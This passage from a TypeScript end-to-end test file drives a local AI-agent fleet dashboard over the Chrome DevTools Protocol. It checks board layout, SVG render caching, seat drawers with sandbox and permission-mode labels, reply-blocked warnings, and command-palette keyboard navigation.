            cur.transform === prev.transform
          ) {
            stableCount += 1;
          } else {
            stableCount = 0;
          }
          prev = cur;
        }
      };

      await waitTimelineSettled(false);

      // 1. Person has not moved or zoomed the board: clicking "Taller" re-fits so "YOU" stays clear of the top buttons.
      await cdp.clickReal("#tl-toggle-tall");
      await waitTimelineSettled(true);
      await cdp.waitFor(
        `(() => {
          const op = document.querySelector("#territory-graph .t-operator");
          const bar = document.querySelector(".canvas-float-tr");
          const head = document.querySelector("header.top");
          if (!op || !bar || !head) return false;
          const ob = op.getBoundingClientRect();
          const topClear = Math.max(bar.getBoundingClientRect().bottom, head.getBoundingClientRect().bottom);
          if (ob.top < topClear) return false;
          const hit = document.elementFromPoint((ob.left + ob.right) / 2, (ob.top + ob.bottom) / 2);
          return hit !== null && (hit === op || op.contains(hit));
        })()`,
      );
      const afterTallerTransform = await cdp.eval<string>(
        'document.getElementById("territory-world").style.transform',
      );
      assert.notEqual(
        afterTallerTransform,
        "translate(0px, 0px) scale(1.000)",
        "board should re-fit when timeline becomes taller",
      );

      // Clicking "Shorter" back to normal height re-fits automatically as well.
      await cdp.clickReal("#tl-toggle-tall");
      await waitTimelineSettled(false);
      assert.notEqual(
        await cdp.eval<string>('document.getElementById("territory-world").style.transform'),
        afterTallerTransform,
        "board should re-fit again when timeline returns to normal height",
      );

      // 2. Person zooms and pans the board themselves: changing timeline height leaves their camera untouched.
      await cdp.clickReal("#zoom-in-btn");
      await new Promise((r) => setTimeout(r, 260));
      const panPt = await cdp.eval<{ x: number; y: number }>(`(() => {
        const vp = document.getElementById("territory-viewport").getBoundingClientRect();
        return { x: Math.round(vp.left + vp.width - 36), y: Math.round(vp.top + vp.height / 2) };
      })()`);
      await cdp.send("Input.dispatchMouseEvent", {
        type: "mouseMoved",
        x: panPt.x,
        y: panPt.y,
      });
      await cdp.send("Input.dispatchMouseEvent", {
        type: "mousePressed",
        x: panPt.x,
        y: panPt.y,
        button: "left",
        clickCount: 1,
      });
      await cdp.send("Input.dispatchMouseEvent", {
        type: "mouseMoved",
        x: panPt.x - 48,
        y: panPt.y + 32,
        buttons: 1,
      });
      await cdp.send("Input.dispatchMouseEvent", {
        type: "mouseReleased",
        x: panPt.x - 48,
        y: panPt.y + 32,
        button: "left",
        clickCount: 1,
      });
      const userTransform = await cdp.eval<string>(
        'document.getElementById("territory-world").style.transform',
      );

      await cdp.clickReal("#tl-toggle-tall");
      await waitTimelineSettled(true);
      assert.equal(
        await cdp.eval<string>('document.getElementById("territory-world").style.transform'),
        userTransform,
        "timeline resize must not override a board panned or zoomed by the person",
      );
      assert.deepEqual(cdp.pageErrors, []);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("caches board SVG across unrelated triage toggles, drags seat cards in place without rebuilding SVG, and uses compositor tooltip transforms", async () => {
    // Waits until all 24 `my-fleet` `msg.get` envelopes (pumped at MSG_FETCH_CONCURRENCY = 4 -> 16
    // `.t-flow` paths), `log.query` (57 rows), `primary.list` (2 stars), and `#account-rail` have
    // finished backfilling and `#territory-graph` has been quiescent across 160ms + 2 rAFs.
    const settleMyFleetAndObserve = async (session: CdpSession) => {
      await session.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await session.chooseLine("my-fleet");
      await session.waitFor(
        'document.querySelector(\'#territory-graph .t-node.is-hub[data-seat="orch"]\') !== null && document.querySelectorAll("#territory-graph .t-flow").length >= 10 && document.querySelectorAll("#territory-graph .t-primary-star").length >= 2 && document.querySelectorAll("#log > *").length >= 50 && !document.getElementById("account-rail").hidden && document.querySelector("#triage-dock .triage-pill") !== null',
      );
      await session.eval(`new Promise((resolve) => {
        const host = document.getElementById("territory-graph");
        let timer = 0;
        const finish = () => {
          obs.disconnect();
          requestAnimationFrame(() => requestAnimationFrame(resolve));
        };
        const reset = () => {
          clearTimeout(timer);
          timer = setTimeout(finish, 160);
        };
        const obs = new MutationObserver((muts) => {
          if (muts.some((m) => m.type === "childList" && m.addedNodes.length > 0)) reset();
        });
        obs.observe(host, { childList: true });
        reset();
      })`);
      await session.eval(`(() => {
        const host = document.getElementById("territory-graph");
        const snapDom = () => [
          "nodes=" + (host?.querySelectorAll(".t-node").length ?? 0),
          "flows=" + (host?.querySelectorAll(".t-flow").length ?? 0),
          "stars=" + (host?.querySelectorAll(".t-primary-star").length ?? 0),
          "pills=" + (host?.querySelectorAll(".t-reply-pill").length ?? 0),
        ].join(",");
        window.__perfSvgReplaces = 0;
        window.__perfLastSnap = snapDom();
        window.__perfSigDiffs = [];
        const obs = new MutationObserver((muts) => {
          for (const m of muts) {
            if (m.type === "childList" && m.addedNodes.length > 0) {
              window.__perfSvgReplaces += 1;
              const nextSnap = snapDom();
              window.__perfSigDiffs.push(window.__perfLastSnap + " -> " + nextSnap);
              window.__perfLastSnap = nextSnap;
            }
          }
        });
        obs.observe(host, { childList: true });
      })()`);
    };

    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await settleMyFleetAndObserve(cdp);

      // 1. Toggling #triage-dock open and closed hits TERRITORY_RENDER_CACHE (0 SVG rebuilds) across 3 fresh page loads
      for (let extraTab = 0; extraTab < 2; extraTab += 1) {
        const extra = await openPage(`http://127.0.0.1:${demoPort}/`);
        try {
          await settleMyFleetAndObserve(extra.cdp);
          await extra.cdp.clickReal("#triage-dock .triage-pill");
          await extra.cdp.waitFor('document.querySelector("#triage-dock .triage-stack") !== null');
          await extra.cdp.clickReal("#triage-dock .triage-pill");
          await extra.cdp.waitFor('document.querySelector("#triage-dock .triage-stack") === null');
          const extraState = await extra.cdp.eval<{ count: number; diffs: string[] }>(
            "({ count: window.__perfSvgReplaces, diffs: window.__perfSigDiffs })",
          );
          assert.equal(
            extraState.count,
            0,
            `fresh tab ${extraTab + 1}: opening and closing #triage-dock must not rebuild #territory-graph SVG (${extraState.diffs.join(" || ")})`,
          );
        } finally {
          await closePage(extra.cdp, extra.targetId);
        }
      }

      await cdp.clickReal("#triage-dock .triage-pill");
      await cdp.waitFor('document.querySelector("#triage-dock .triage-stack") !== null');
      await cdp.clickReal("#triage-dock .triage-pill");
      await cdp.waitFor('document.querySelector("#triage-dock .triage-stack") === null');
      const mainState = await cdp.eval<{ count: number; diffs: string[] }>(
        "({ count: window.__perfSvgReplaces, diffs: window.__perfSigDiffs })",
      );
      assert.equal(
        mainState.count,
        0,
        `opening and closing #triage-dock must not rebuild #territory-graph SVG (${mainState.diffs.join(" || ")})`,
      );

      // 2. Hovering a seat card positions #canvas-tooltip via translate3d and uses 0 drop-shadows / backdrop blurs on board
      const cardSeat = await cdp.eval<string>(`(() => {
        const n =
          document.querySelector('#territory-graph .t-node[data-seat="ui"]') ??
          document.querySelector("#territory-graph .t-node[data-seat]:not(.is-hub)");
        return n?.getAttribute("data-seat") ?? "";
      })()`);
      assert.notEqual(cardSeat, "", "expected a non-hub seat card on the board");
      const hoveredCard = await cdp.hoverForCanvasTooltip(
        `#territory-graph .t-node[data-seat=${JSON.stringify(cardSeat)}]`,
      );
      const cardPt = {
        seat: cardSeat,
        x: Math.round(hoveredCard.x),
        y: Math.round(hoveredCard.y),
      };
      const compositorCheck = await cdp.eval<{
        tipTransform: string;
        nodeFilter: string;
        hdrBackdrop: string;
      }>(`(() => {
        const tip = document.getElementById("canvas-tooltip");
        const box = document.querySelector("#territory-graph .t-node-box");
        const hdr = document.querySelector(".top-left");
        return {
          tipTransform: tip?.style.transform ?? "",
          nodeFilter: box ? getComputedStyle(box).filter : "",
          hdrBackdrop: hdr ? (getComputedStyle(hdr).backdropFilter || getComputedStyle(hdr).webkitBackdropFilter || "none") : "none",
        };
      })()`);
      assert.ok(
        compositorCheck.tipTransform.startsWith("translate3d("),
        `expected translate3d on #canvas-tooltip, got ${compositorCheck.tipTransform}`,
      );
      assert.equal(
        compositorCheck.nodeFilter,
        "none",
        "board seat cards must not apply SVG drop-shadow filter",
      );
      assert.equal(
        compositorCheck.hdrBackdrop,
        "none",
        "persistent top bar over board must not apply backdrop-filter blur",
      );

      // 3. Dragging a seat card across multiple frames mutates <g transform> with 0 SVG replacements during move
      await cdp.eval("window.__perfSvgReplaces = 0");
      await cdp.send("Input.dispatchMouseEvent", {
        type: "mousePressed",
        x: cardPt.x,
        y: cardPt.y,
        button: "left",
        buttons: 1,
        clickCount: 1,
      });
      for (let i = 1; i <= 8; i++) {
        await cdp.send("Input.dispatchMouseEvent", {
          type: "mouseMoved",
          x: cardPt.x + i * 7,
          y: cardPt.y + i * 4,
          button: "left",
          buttons: 1,
        });
      }
      await cdp.waitFor(
        `Boolean(document.querySelector('#territory-graph .t-node[data-seat="${cardPt.seat}"]')?.getAttribute("transform")?.startsWith("translate("))`,
      );
      assert.equal(
        await cdp.eval<number>("window.__perfSvgReplaces"),
        0,
        "dragging a seat card must update transforms in place with zero SVG replacements during move",
      );
      await cdp.send("Input.dispatchMouseEvent", {
        type: "mouseReleased",
        x: cardPt.x + 56,
        y: cardPt.y + 32,
        button: "left",
        buttons: 0,
        clickCount: 1,
      });
      await cdp.waitFor('!document.getElementById("ctrl-reset-pos").hidden');
      const afterRect = await cdp.eval<{ dx: number; dy: number }>(`(() => {
        const n = document.querySelector('#territory-graph .t-node[data-seat="${cardPt.seat}"]');
        const r = n.querySelector(".t-node-box").getBoundingClientRect();
        return {
          dx: Math.round(r.left + r.width * 0.45) - ${cardPt.x},
          dy: Math.round(r.top + r.height * 0.5) - ${cardPt.y},
        };
      })()`);
      assert.ok(Math.abs(afterRect.dx - 56) <= 10 && Math.abs(afterRect.dy - 32) <= 10);

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("hosts by what they declare, Codex sandbox/quota/transcript, and reply_blocked before sending (#704)", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && document.getElementById("line-select")?.options.length > 0',
      );

      // 1. Switch to my-fleet and inspect Codex seat @build: icon/name, sandbox pill, quota windows,
      //    read-only transcript, and no Enter button when attach_command is null.
      await cdp.eval(`(() => {
        const sel = document.getElementById("line-select");
        sel.value = "my-fleet";
        sel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      await cdp.waitFor(
        'document.querySelector(\'#territory-graph [data-seat="build"]\') !== null && !document.getElementById("account-rail").hidden',
      );
      const codexRailText = await cdp.eval<string>(
        'document.getElementById("account-rail")?.textContent ?? ""',
      );
      assert.ok(
        codexRailText.includes("46%"),
        `expected Codex quota on account rail: ${codexRailText}`,
      );

      // Open @build via Quick Jump (⌘K) and verify Codex has no Enter button in the palette or drawer,
      // displays Sandbox: workspace-write, and streams its read-only transcript.
      await cdp.click("#quick-dispatch-btn");
      await cdp.waitFor('!document.getElementById("cmd-palette").hidden');
      await cdp.eval(`(() => {
        const inp = document.getElementById("now-text");
        inp.value = "build";
        inp.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);
      await cdp.waitFor(
        '(document.getElementById("pal-results")?.textContent ?? "").includes("@build")',
      );
      const palRowButtons = await cdp.eval<string[]>(`(() => {
        const row = Array.from(document.querySelectorAll("#pal-results .pal-res-row")).find((r) =>
          (r.textContent ?? "").includes("@build"),
        );
        return row ? Array.from(row.querySelectorAll("button")).map((b) => (b.textContent ?? "").trim()) : [];
      })()`);
      assert.equal(
        palRowButtons.includes("Enter"),
        false,
        `Codex without attach_command must not show Enter in palette: ${JSON.stringify(palRowButtons)}`,
      );
      await cdp.eval(`(() => {
        const row = Array.from(document.querySelectorAll("#pal-results .pal-res-row")).find((r) =>
          (r.textContent ?? "").includes("@build"),
        );
        row?.querySelector("button").click();
      })()`);
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && (document.getElementById("drawer-seat-name")?.textContent ?? "").includes("build")',
      );
      const buildDrawer = await cdp.eval<{
        sub: string;
        sandbox: string | null;
        hasEnter: boolean;
        txTabHidden: boolean;
      }>(`(() => ({
        sub: document.getElementById("drawer-seat-sub")?.textContent ?? "",
        sandbox: document.querySelector("#drawer-health-sec [data-seat-sandbox]")?.textContent ?? null,
        hasEnter: Array.from(document.querySelectorAll("#drawer-actions button")).some((b) =>
          (b.textContent ?? "").includes("Enter"),
        ),
        txTabHidden: Boolean(document.getElementById("drawer-tab-transcript")?.hidden),
      }))()`);
      assert.ok(buildDrawer.sub.includes("codex"), `expected codex host label: ${buildDrawer.sub}`);
      assert.equal(buildDrawer.sandbox, "Sandbox: workspace-write");
      assert.equal(buildDrawer.hasEnter, false);
      assert.equal(buildDrawer.txTabHidden, false);
      await cdp.click("#drawer-tab-transcript");
      await cdp.waitFor(
        '(document.getElementById("drawer-tx-list")?.textContent ?? "").includes("Built packages/local cleanly")',
      );

      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');

      // 2. Switch to team-line: @api (Codex, reply_blocked: "collaborators") warns directly on its
      //    board card AND in its seat drawer composer BEFORE writing a message.
      await cdp.eval(`(() => {
        const sel = document.getElementById("line-select");
        sel.value = "team-line";
        sel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      await cdp.waitFor(
        'document.querySelector(\'#territory-graph [data-seat="api"][data-reply-blocked="collaborators"]\') !== null',
      );
      const boardCardText = await cdp.eval<string>(
        'document.querySelector(\'#territory-graph [data-seat="api"]\')?.textContent ?? ""',
      );
      assert.ok(
        boardCardText.includes("No reply") || boardCardText.includes("Receives only"),
        `expected reply_blocked indicator on board card: ${boardCardText}`,
      );

      await cdp.eval(`(() => {
        const node = document.querySelector('#territory-graph [data-seat="api"]');
        const r = node.getBoundingClientRect();
        const cx = r.left + r.width / 2;
        const cy = r.top + r.height / 2;
        node.dispatchEvent(new PointerEvent("pointerdown", { bubbles: true, button: 0, clientX: cx, clientY: cy }));
        window.dispatchEvent(new PointerEvent("pointerup", { bubbles: true, button: 0, clientX: cx, clientY: cy }));
      })()`);
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && (document.getElementById("drawer-seat-name")?.textContent ?? "").includes("api")',
      );
      const apiReplyBlocked = await cdp.eval<{
        sandbox: string | null;
        healthWarn: string;
        composeWarnHidden: boolean;
        composeWarn: string;
      }>(`(() => ({
        sandbox: document.querySelector("#drawer-health-sec [data-seat-sandbox]")?.textContent ?? null,
        healthWarn: document.querySelector("#drawer-health-sec .drawer-reply-blocked")?.textContent ?? "",
        composeWarnHidden: Boolean(document.getElementById("drawer-compose-warn")?.hidden),
        composeWarn: document.getElementById("drawer-compose-warn")?.textContent ?? "",
      }))()`);
      assert.equal(apiReplyBlocked.sandbox, "Sandbox: read-only");
      assert.equal(apiReplyBlocked.composeWarnHidden, false);
      assert.ok(apiReplyBlocked.composeWarn.includes("other people take part in its line"));
      assert.ok(apiReplyBlocked.composeWarn.includes('start.options.batolin_socket to "allow"'));
      assert.ok(apiReplyBlocked.healthWarn.includes("Receives only"));

      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');

      // 3. Declaring a Codex seat from the page offers Codex + model and clearly states on both
      //    form and confirmation that Codex has no per-action confirmation mode.
      await cdp.click("#new-seat-btn");
      await cdp.waitFor(
        '!document.getElementById("seat-form-sheet").hidden && document.getElementById("sf-host") !== null',
      );
      await cdp.eval(`(() => {
        const hostSel = document.getElementById("sf-host");
        hostSel.value = "codex";
        hostSel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      await cdp.waitFor('document.getElementById("sf-model") !== null');
      const formCheck = await cdp.eval<{ text: string; modelVal: string }>(`(() => ({
        text: document.getElementById("seat-form-sheet")?.textContent ?? "",
        modelVal: document.getElementById("sf-model")?.value ?? "",
      }))()`);
      assert.ok(formCheck.text.includes("Codex runs only in a git repository."));
      assert.ok(formCheck.text.includes("no mode that asks you each time"));
      assert.equal(formCheck.modelVal, "gpt-5-codex");

      await cdp.eval(`(() => {
        const nameInp = document.getElementById("sf-name");
        nameInp.value = "codex-audit";
        nameInp.dispatchEvent(new Event("input", { bubbles: true }));
        const cwdInp = document.getElementById("sf-cwd");
        cwdInp.value = "/srv/batolin";
        cwdInp.dispatchEvent(new Event("input", { bubbles: true }));
        const modeSel = document.getElementById("sf-permission-mode");
        modeSel.value = "read-only";
        modeSel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      await cdp.click("#sf-preview-btn");
      await cdp.waitFor('document.getElementById("sf-confirm-add-btn") !== null');
      const confirmText = await cdp.eval<string>(
        'document.getElementById("seat-form-sheet")?.textContent ?? ""',
      );
      assert.ok(
        confirmText.includes(
          'This host has no mode that asks you each time; commands allowed in "read-only" run without asking.',
        ),
        `expected no-ask warning on Codex confirmation screen: ${confirmText}`,
      );
      await cdp.click("#seat-form-sheet .prop-head button.ic-btn");
      await cdp.waitFor('document.getElementById("seat-form-sheet").hidden');

      assert.deepEqual(cdp.pageErrors, []);
      assert.deepEqual(cdp.consoleErrors, []);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("collapses no-transcript hosts (OpenCode) to a clean single-column drawer without right-pane void, shows Mode: read-only, and restores split layout on transcript hosts", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && document.getElementById("line-select")?.options.length > 0',
      );

      // Add an OpenCode seat via the Add Seat dialog on `default`
      await cdp.eval(`(() => {
        const sel = document.getElementById("line-select");
        sel.value = "default";
        sel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      await cdp.waitFor(
        "document.querySelector('#territory-graph [data-seat=\"alpha\"]') !== null",
      );
      await cdp.click("#new-seat-btn");
      await cdp.waitFor(
        '!document.getElementById("seat-form-sheet").hidden && document.getElementById("sf-host") !== null',
      );
      await cdp.eval(`(() => {
        const hostSel = document.getElementById("sf-host");
        hostSel.value = "opencode";
        hostSel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      await cdp.waitFor('document.getElementById("sf-host").value === "opencode"');
      await cdp.eval(`(() => {
        const nameInp = document.getElementById("sf-name");
        nameInp.value = "oc-bench";
        nameInp.dispatchEvent(new Event("input", { bubbles: true }));
        const cwdInp = document.getElementById("sf-cwd");
        cwdInp.value = "/srv/batolin";
        cwdInp.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);
      await cdp.click("#sf-preview-btn");
      await cdp.waitFor('document.getElementById("sf-confirm-add-btn") !== null');
      await cdp.click("#sf-confirm-add-btn");
      await cdp.waitFor(
        'document.getElementById("seat-form-sheet").hidden && !document.getElementById("seat-drawer").hidden && (document.getElementById("drawer-seat-name")?.textContent ?? "").includes("oc-bench")',
      );

      const ocLayout = await cdp.eval<{
        noTxClass: boolean;
        tabsHidden: boolean;
        txPaneHidden: boolean;
        drawerWidth: number;
        splitWidth: number;
        overviewWidth: number;
        modePill: string | null;
        noTxNote: string;
        detailText: string;
      }>(`(() => {
        const drawer = document.getElementById("seat-drawer");
        const split = drawer.querySelector(".drawer-split");
        const overview = document.getElementById("drawer-overview-pane");
        const note = document.getElementById("drawer-no-tx-note");
        return {
          noTxClass: drawer.classList.contains("is-no-transcript"),
          tabsHidden: Boolean(document.getElementById("drawer-tabs")?.hidden),
          txPaneHidden: Boolean(document.getElementById("drawer-transcript-pane")?.hidden),
          drawerWidth: Math.round(drawer.getBoundingClientRect().width),
          splitWidth: Math.round(split.getBoundingClientRect().width),
          overviewWidth: Math.round(overview.getBoundingClientRect().width),
          modePill: document.querySelector("#drawer-health-sec [data-seat-sandbox]")?.textContent ?? null,
          noTxNote: note && !note.hidden ? (note.textContent ?? "") : "",
          detailText: document.getElementById("drawer-detail")?.textContent ?? "",
        };
      })()`);

      assert.equal(ocLayout.noTxClass, true, "drawer collapses into .is-no-transcript mode");
      assert.equal(ocLayout.tabsHidden, true, "single-tab bar hidden when transcript unsupported");
      assert.equal(ocLayout.txPaneHidden, true);
      assert.ok(
        ocLayout.drawerWidth <= 580,
        `expected compact single-column drawer width <= 580px, got ${ocLayout.drawerWidth}`,
      );
      assert.ok(
        Math.abs(ocLayout.overviewWidth - ocLayout.splitWidth) <= 4,
        `overview pane must fill full inner split width with zero empty right column (overview=${ocLayout.overviewWidth}, split=${ocLayout.splitWidth})`,
      );
      assert.equal(
        ocLayout.modePill,
        "Mode: read-only",
        "OpenCode read-only must display 'Mode: read-only', never 'Sandbox: read-only'",
      );
      assert.ok(
        ocLayout.noTxNote.includes("does not provide a live session transcript"),
        `expected concise no-transcript explanation, got: ${ocLayout.noTxNote}`,
      );
      assert.ok(
        ocLayout.detailText.includes("permission moderead-only") &&
          !ocLayout.detailText.includes("sandboxread-only"),
        `expected 'permission mode' in state object fields: ${ocLayout.detailText}`,
      );

      // Clean up temporary OpenCode seat and verify opening `@alpha` restores full 2-column split drawer
      await cdp.click("#drawer-remove-seat-btn");
      await cdp.waitFor('document.getElementById("sf-confirm-remove-btn") !== null');
      await cdp.click("#sf-confirm-remove-btn");
      await cdp.waitFor(
        'document.getElementById("seat-form-sheet").hidden && document.getElementById("seat-drawer").hidden',
      );

      await cdp.clickReal('#territory-graph [data-seat="alpha"]');
      await cdp.waitFor(
        '(() => { const d = document.getElementById("seat-drawer"); return d !== null && !d.hidden && d.classList.contains("is-open") && d.getAnimations().every((a) => a.playState !== "running") && (document.getElementById("drawer-seat-name")?.textContent ?? "").includes("alpha"); })()',
      );
      const restored = await cdp.eval<{
        noTxClass: boolean;
        tabsHidden: boolean;
        txPaneHidden: boolean;
        drawerWidth: number;
        noteHidden: boolean;
      }>(`(() => {
        const drawer = document.getElementById("seat-drawer");
        const note = document.getElementById("drawer-no-tx-note");
        return {
          noTxClass: drawer.classList.contains("is-no-transcript"),
          tabsHidden: Boolean(document.getElementById("drawer-tabs")?.hidden),
          txPaneHidden: Boolean(document.getElementById("drawer-transcript-pane")?.hidden),
          drawerWidth: Math.round(drawer.getBoundingClientRect().width),
          noteHidden: note === null || note.hidden,
        };
      })()`);
      assert.equal(restored.noTxClass, false);
      assert.equal(restored.tabsHidden, false);
      assert.equal(restored.txPaneHidden, false);
      assert.ok(
        restored.drawerWidth >= 850,
        `expected restored 2-column width >= 850, got ${restored.drawerWidth}`,
      );
      assert.equal(restored.noteHidden, true);

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("renders full-width #cmd-palette search and aligned rows without stale warning/disabled button, and navigates seats and lines with ArrowDown/Up + Enter", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("my-fleet");
      await cdp.waitFor('document.querySelectorAll("#territory-graph [data-seat]").length >= 1');
      await cdp.click("#quick-dispatch-btn");
      await cdp.waitFor(
        '!document.getElementById("cmd-palette").hidden && document.querySelectorAll("#pal-results .pal-res-row").length >= 3',
      );

      const geom = await cdp.eval<{
        inputWidth: number;
        paletteWidth: number;
        hasDisabledSend: boolean;
        noteHidden: boolean;
        noteText: string;
        rowCount: number;
        minRowWidth: number;
        enterRightSpread: number;
        enterLabels: string[];
        firstActive: boolean;
      }>(`(() => {
        const pal = document.getElementById("cmd-palette");
        const inp = document.getElementById("now-text");
        const noteRow = document.getElementById("now-note-row");
        const note = document.getElementById("now-note");
        const rows = Array.from(document.querySelectorAll("#pal-results .pal-res-row"));
        const enters = Array.from(document.querySelectorAll("#pal-results .pal-row-enter"));
        const enterRights = enters.map((b) => Math.round(b.getBoundingClientRect().right));
        const enterRightSpread =
          enterRights.length > 1 ? Math.max(...enterRights) - Math.min(...enterRights) : 0;
        return {
          inputWidth: Math.round(inp.getBoundingClientRect().width),
          paletteWidth: Math.round(pal.getBoundingClientRect().width),
          hasDisabledSend: document.getElementById("now-send") !== null,
          noteHidden: Boolean(noteRow?.hidden),
          noteText: (note?.textContent ?? "").trim(),
          rowCount: rows.length,
          minRowWidth: Math.min(...rows.map((r) => Math.round(r.getBoundingClientRect().width))),
          enterRightSpread,
          enterLabels: enters.map((b) => (b.textContent ?? "").trim()),
          firstActive: rows[0]?.classList.contains("is-active") === true,
        };
      })()`);

      assert.ok(
        geom.inputWidth >= geom.paletteWidth - 110,
        `search input must span full palette width (input=${geom.inputWidth}, palette=${geom.paletteWidth})`,
      );
      assert.equal(geom.hasDisabledSend, false, "stale disabled #now-send button must be removed");
      assert.equal(geom.noteHidden, true, "note row stays hidden without permanent warning text");
      assert.equal(geom.noteText, "");
      assert.ok(
        geom.minRowWidth >= geom.paletteWidth - 40,
        `every result row must span full width (minRow=${geom.minRowWidth}, palette=${geom.paletteWidth})`,
      );
      assert.ok(
        geom.enterRightSpread <= 2,
        `Enter session buttons must align cleanly along right edge (spread=${geom.enterRightSpread}px)`,
      );
      for (const lbl of geom.enterLabels) {
        assert.equal(lbl, "Enter session");
      }
      assert.equal(geom.firstActive, true, "first palette row starts active for keyboard Enter");

      // ArrowDown / ArrowUp moves active selection cleanly
      await cdp.eval(`(() => {
        const inp = document.getElementById("now-text");
        inp.focus();
        inp.dispatchEvent(new KeyboardEvent("keydown", { key: "ArrowDown", bubbles: true, cancelable: true }));
      })()`);
      assert.equal(
        await cdp.eval<number>(
          'Number(document.querySelector("#pal-results .pal-res-row.is-active")?.getAttribute("data-pal-idx") ?? -1)',
        ),
        1,
      );
      await cdp.eval(`(() => {
        const inp = document.getElementById("now-text");
        inp.dispatchEvent(new KeyboardEvent("keydown", { key: "ArrowUp", bubbles: true, cancelable: true }));
      })()`);
      assert.equal(
        await cdp.eval<number>(
          'Number(document.querySelector("#pal-results .pal-res-row.is-active")?.getAttribute("data-pal-idx") ?? -1)',
        ),
        0,
      );

      // Search a line name (`solo-desk`), move to the Lines row, press Enter -> switches line!
      await cdp.eval(`(() => {
        const inp = document.getElementById("now-text");
        inp.value = "solo-desk";
        inp.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);
      await cdp.waitFor('document.querySelector("#pal-results .pal-res-row.is-line") !== null');
      await cdp.eval(`(() => {
        const lineRow = document.querySelector("#pal-results .pal-res-row.is-line");
        const targetIdx = Number(lineRow.getAttribute("data-pal-idx"));
        const inp = document.getElementById("now-text");
        for (let i = 0; i < targetIdx; i += 1) {
          inp.dispatchEvent(new KeyboardEvent("keydown", { key: "ArrowDown", bubbles: true, cancelable: true }));
        }
        document.getElementById("now-composer").dispatchEvent(new Event("submit", { bubbles: true, cancelable: true }));
      })()`);
      await cdp.waitFor(
        'document.getElementById("cmd-palette").hidden && document.getElementById("line-select").value === "solo-desk"',
      );

      // Search a seat on another line (`orch`) and submit -> switches line and opens Seat Drawer;
      // also verify when viewing `solo-desk` while default line differs (`my-fleet`), only one line
      // carries `current`, the viewed line carries `viewing`, and the default-line button names the line.
      await cdp.click("#quick-dispatch-btn");
      await cdp.waitFor('!document.getElementById("cmd-palette").hidden');
      const diffCheck = await cdp.eval<{
        curBadges: string[];
        viewBadges: string[];
        useBtnText: string;
        useBtnDisabled: boolean;
        useBtnTitle: string;
        enterTitles: string[];
      }>(`(() => {
        const lineRows = Array.from(document.querySelectorAll("#pal-results .pal-res-row.is-line"));
        const curBadges = lineRows
          .filter((r) => r.querySelector(".pal-cur-badge") !== null)
          .map((r) => (r.querySelector(".pal-row-title")?.textContent ?? "").trim());
        const viewBadges = lineRows
          .filter((r) => r.querySelector(".pal-view-badge") !== null)
          .map((r) => (r.querySelector(".pal-row-title")?.textContent ?? "").trim());
        const useBtn = document.getElementById("pal-use-line-btn");
        const enterTitles = Array.from(document.querySelectorAll("#pal-results .pal-row-enter")).map(
          (b) => b.getAttribute("title") ?? "",
        );
        return {
          curBadges,
          viewBadges,
          useBtnText: (useBtn?.textContent ?? "").trim(),
          useBtnDisabled: Boolean(useBtn?.disabled),
          useBtnTitle: useBtn?.getAttribute("title") ?? "",
          enterTitles,
        };
      })()`);
      assert.equal(diffCheck.curBadges.length, 1, "strictly one line is marked current");
      assert.equal(diffCheck.viewBadges.length, 1, "strictly one line is marked viewing");
      assert.ok(
        diffCheck.viewBadges[0]?.includes("solo-desk"),
        `expected solo-desk marked viewing, got ${JSON.stringify(diffCheck.viewBadges)}`,
      );
      assert.equal(
        diffCheck.curBadges[0]?.includes("solo-desk"),
        false,
        "solo-desk must not be marked current while another line is default",
      );
      assert.equal(diffCheck.useBtnText, "Make solo-desk the default line");
      assert.equal(diffCheck.useBtnDisabled, false);
      assert.equal(
        diffCheck.useBtnTitle,
        "Commands without a line in your terminal act on this one",
      );
      for (const title of diffCheck.enterTitles) {
        assert.equal(title, "Open host session in terminal");
      }

      // Click `Make solo-desk the default line` -> updates receipt & disables button, then restore original default line
      const origDefaultLine = await cdp.eval<string>(
        `(() => {
          const opt = Array.from(document.getElementById("line-select").options).find((o) =>
            (o.textContent ?? "").includes("(current)"),
          );
          return opt?.value ?? "default";
        })()`,
      );
      await cdp.click("#pal-use-line-btn");
      await cdp.waitFor(
        'document.getElementById("pal-use-line-btn").disabled && (document.getElementById("pal-use-line-btn").textContent ?? "").trim() === "solo-desk is the default line" && (document.getElementById("now-receipt").textContent ?? "").includes("Made solo-desk the default line")',
      );
      if (origDefaultLine !== "solo-desk") {
        await cdp.chooseLine(origDefaultLine);
        await cdp.waitFor(
